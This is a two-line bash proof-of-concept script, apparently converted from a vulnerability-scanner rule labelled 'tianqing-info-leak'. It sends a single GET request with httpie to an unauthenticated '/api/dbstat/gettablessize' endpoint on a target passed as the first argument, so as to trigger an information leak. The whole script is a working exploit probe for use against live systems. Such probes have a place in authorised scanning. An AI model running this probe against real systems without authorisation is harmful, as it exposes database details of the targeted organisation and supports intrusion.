#!/bin/bash
# Converted from pocs\tianqing-info-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/api/dbstat/gettablessize"
